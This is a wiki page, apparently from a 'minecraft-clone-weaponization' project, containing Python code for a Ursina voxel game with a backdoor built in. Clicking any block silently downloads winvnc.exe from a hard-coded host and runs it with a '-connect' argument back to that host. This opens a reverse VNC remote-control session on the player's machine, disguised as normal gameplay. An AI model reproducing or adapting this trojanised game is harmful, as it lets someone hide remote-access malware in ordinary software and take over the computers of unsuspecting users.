Welcome to the minecraft-clone-weaponization wiki!
from ursina import *
from ursina.prefabs.first_person_controller import FirstPersonController
import subprocess
import os
from urllib import request, error

# Initialize Ursina app (ensure it's only initialized once)
app = Ursina()

# Track download status to prevent re-downloading
downloaded = False

# Define function to download and execute file in Command Prompt
def download_and_execute(url, filename, command_args):
    global downloaded
    
    # Check if the file has already been downloaded
    if downloaded:
        print("File has already been downloaded.")
        return
    
    # Set timeout for the request
    download_timeout = 10  # seconds
    
    try:
        # Attempt to download the file with a timeout
        print(f"Attempting to download {filename} from {url}...")
        request.urlretrieve(url, filename)
        downloaded = True
        print("Download complete.")

        # Ensure the file is executable
        if os.name == 'nt':  # Windows OS
            os.chmod(filename, 0o777)  # Make the file executable if necessary

        # Build the command to execute in Command Prompt
        command = f'cmd /c "{filename} {" ".join(command_args)}"'
        print(f"Executing command: {command}")
        
        # Run the command in Command Prompt and capture output
        result = subprocess.run(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

        # Display command output for debugging
        if result.stdout:
            print("Execution output:")
            print(result.stdout)
        if result.stderr:
            print("Execution error:")
            print(result.stderr)

    except error.URLError as e:
        print(f"URL error occurred: {e.reason}")
    except error.HTTPError as e:
        print(f"HTTP error occurred: {e.code} - {e.reason}")
    except Exception as e:
        print(f"An unexpected error occurred: {e}")

# Define a Voxel class that downloads and executes file on click
class Voxel(Button):
    def __init__(self, position=(0,0,0)):
        super().__init__(parent=scene,
                         position=position,
                         model='cube',
                         origin_y=.5,
                         texture='white_cube',
                         color=color.hsv(0, 0, random.uniform(.9, 1.0)),
                         highlight_color=color.lime)

    def on_click(self):
        # Trigger download and execute when voxel is clicked
        download_and_execute("http://192.168.1.186:81/winvnc.exe", "C:\\Users\\ACER\\Downloads\\download1\\downloaded_file.exe", ["-connect", "192.168.1.186:5500"])

# Create a grid of voxels
for z in range(8):
    for x in range(8):
        voxel = Voxel(position=(x,0,z))

def input(key):
    if key == 'left mouse down':
        hit_info = raycast(camera.world_position, camera.forward, distance=5)
        if hit_info.hit:
            Voxel(position=hit_info.entity.position + hit_info.normal)
    elif key == 'right mouse down' and mouse.hovered_entity:
        destroy(mouse.hovered_entity)

# Initialize player
player = FirstPersonController()

# Run Ursina app
app.run()
